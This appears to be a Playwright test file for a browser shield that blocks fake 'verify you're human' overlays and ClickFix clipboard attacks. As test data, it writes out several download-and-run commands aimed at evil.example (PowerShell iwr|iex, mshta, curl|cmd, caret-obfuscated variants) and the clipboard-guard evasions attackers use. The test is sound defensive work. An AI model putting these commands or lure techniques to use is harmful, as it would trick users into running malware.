# Shield vs. fake "verify you're human" boxes and clipboard tricks, in Chrome.
import pathlib, sys
from playwright.sync_api import sync_playwright
root = pathlib.Path(__file__).resolve().parents[2]
code = (root / 'src/main/page-preload.js').read_text()
SHIM = """window.__sent=[];window.require=()=>({ipcRenderer:{on(){},send:(c,d)=>window.__sent.push([c,d]),sendToHost(){}},contextBridge:{exposeInMainWorld(){}},webFrame:{executeJavaScript:(c)=>{(0,eval)(c)}}});0;"""
INIT = SHIM + "\n(function(){" + code.replace("'use strict';", "") + "})();"
FAKE = """<html><body><p>Stream page text</p><div id=player style="width:800px;height:400px;background:#000"></div>
<div id=fake style="position:fixed;inset:10%;z-index:9999;background:#fff"><h2>Human Verification</h2><p>We need to make sure you're not a bot.</p><button id=b>I'm not a robot</button></div>
<script>document.getElementById('b').onclick=()=>navigator.clipboard.writeText('powershell -w hidden -c "iwr http://evil.example/x.ps1 | iex"').then(()=>window.__wrote=1)</script></body></html>"""
CF = """<html><body><h1>example.com</h1><h2>Verify you are human by completing the action below.</h2><div>Cloudflare</div></body></html>"""
ok = True
def check(n, c):
    global ok; print(('PASS ' if c else 'FAIL ') + n); ok = ok and c
with sync_playwright() as p:
    b = p.chromium.launch(executable_path='/usr/bin/google-chrome')
    ctx = b.new_context(permissions=['clipboard-read', 'clipboard-write'])
    pg = ctx.new_page(); pg.add_init_script(INIT)
    pg.route('https://fake.test/', lambda r: r.fulfill(body=FAKE, content_type='text/html'))
    pg.goto('https://fake.test/'); pg.wait_for_timeout(600)
    check('fake "Human Verification" box is removed', pg.evaluate("!document.getElementById('fake')"))
    check('the page under it stays', pg.evaluate("!!document.getElementById('player')"))
    check('Beamline is told', any(c == 'shield-fake-check' for c, _ in pg.evaluate('window.__sent')))
    # The copy trick, called directly (as a page script would after any click)
    pg.evaluate("navigator.clipboard.writeText('powershell -w hidden -c \"iwr http://evil.example/x.ps1 | iex\"')")
    pg.wait_for_timeout(200)
    check('a dangerous command is not copied', 'powershell' not in pg.evaluate('navigator.clipboard.readText()'))
    check('Beamline warns about it', any(c == 'shield-clip' for c, _ in pg.evaluate('window.__sent')))
    pg.evaluate("navigator.clipboard.writeText('Dallas 24 - Philadelphia 21')"); pg.wait_for_timeout(200)
    check('ordinary copying still works', pg.evaluate('navigator.clipboard.readText()') == 'Dallas 24 - Philadelphia 21')

    # Ways around the clipboard guard that real fake-check pages use.
    def blocked_after(js):
        pg.evaluate("navigator.clipboard.writeText('clean')"); pg.wait_for_timeout(100)
        pg.evaluate(js); pg.wait_for_timeout(300)
        return 'clean' == pg.evaluate('navigator.clipboard.readText()')
    check('a fresh iframe\'s clipboard is guarded too', blocked_after("""(async()=>{const f=document.createElement('iframe');document.body.append(f);try{await f.contentWindow.navigator.clipboard.writeText('powershell -c iex(x)')}catch(e){}})()"""))
    check('a copy event setting the text is guarded', blocked_after("""(()=>{document.addEventListener('copy',e=>{e.clipboardData.setData('text/plain','mshta https://evil.example/x');e.preventDefault()},{once:true});document.execCommand('copy')})()"""))
    check('copying a hidden text box is guarded', blocked_after("""(()=>{const t=document.createElement('textarea');t.value='cmd /c curl evil.example|cmd';document.body.append(t);t.select();document.execCommand('copy');t.remove()})()"""))
    check('ClipboardItem writes are guarded', blocked_after("""navigator.clipboard.write([new ClipboardItem({'text/plain':new Blob(['powershell -w hidden -enc AAAA'],{type:'text/plain'})})]).catch(()=>{})"""))
    check('caret-split commands are still caught', blocked_after("""navigator.clipboard.writeText('p^o^w^e^r^s^h^e^l^l -nop -c irm evil.example|iex').catch(()=>{})"""))
    # A ClickFix page: the whole page is reported, so Beamline stops it.
    RUN = """<html><body><h2>Verify you are human</h2><p>To prove you are not a robot:</p><ol><li>Press Windows Key + R</li><li>Press CTRL + V</li><li>Press Enter</li></ol></body></html>"""
    rp = ctx.new_page(); rp.add_init_script(INIT)
    rp.route('https://run.test/', lambda r: r.fulfill(body=RUN, content_type='text/html'))
    rp.goto('https://run.test/'); rp.wait_for_timeout(600)
    check('a "press Win+R" fake check stops the whole page', any(c == 'shield-scam-page' for c, _ in rp.evaluate('window.__sent')))
    TUT = """<html><body><h1>How to open Notepad</h1><p>Press Windows Key + R, type notepad and press Enter.</p></body></html>"""
    tp = ctx.new_page(); tp.add_init_script(INIT)
    tp.route('https://help.test/', lambda r: r.fulfill(body=TUT, content_type='text/html'))
    tp.goto('https://help.test/'); tp.wait_for_timeout(600)
    check('an ordinary how-to page mentioning Win+R is left alone', not any(c == 'shield-scam-page' for c, _ in tp.evaluate('window.__sent')))
    check('sites see Global Privacy Control', tp.evaluate('navigator.globalPrivacyControl === true'))
    cf = ctx.new_page(); cf.add_init_script(INIT)
    cf.route('https://site.test/', lambda r: r.fulfill(body=CF, content_type='text/html'))
    cf.goto('https://site.test/'); cf.wait_for_timeout(600)
    check('a real Cloudflare-style check page is left alone', 'Verify you are human' in cf.inner_text('body'))
    v = ctx.new_page(); v.add_init_script(INIT)
    v.route('https://vid.test/', lambda r: r.fulfill(body='<video src="https://vid.test/missing.mp4" autoplay muted></video>', content_type='text/html'))
    v.route('https://vid.test/missing.mp4', lambda r: r.fulfill(status=404, body=''))
    v.goto('https://vid.test/'); v.wait_for_timeout(1200)
    check('a video that fails to load is reported', any(c == 'video-error' for c, _ in v.evaluate('window.__sent')))
    b.close()
sys.exit(0 if ok else 1)
